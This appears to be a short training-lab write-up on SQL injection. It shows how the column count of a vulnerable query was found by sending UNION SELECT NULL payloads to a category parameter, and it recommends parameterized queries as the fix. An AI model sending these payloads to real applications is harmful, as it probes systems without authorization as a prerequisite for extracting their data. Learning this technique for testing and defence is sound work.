# SQL Injection UNION Attack - Determining Number of Columns

## Vulnerability

SQL Injection

## Objective

Determine the number of columns returned by the original SQL query.

## Discovery

The category parameter was vulnerable to SQL Injection.

## Exploitation Steps

1. Intercepted the request.
2. Injected UNION queries with increasing numbers of NULL values.
3. Tested:

```sql
' UNION SELECT NULL--
```

Returned an error.

4. Tested:

```sql
' UNION SELECT NULL,NULL--
```

Returned an error.

5. Tested:

```sql
' UNION SELECT NULL,NULL,NULL--
```

No error was returned.

6. Determined that the original query returned 3 columns.

## Root Cause

User input was concatenated directly into an SQL query.

## Why This Matters

UNION attacks require both queries to return the same number of columns.

Determining the column count is a prerequisite for data extraction.

## Remediation

Use parameterized queries and avoid concatenating user input into SQL statements.

## Key Takeaway

Before extracting data with UNION attacks, determine how many columns are returned by the original query.
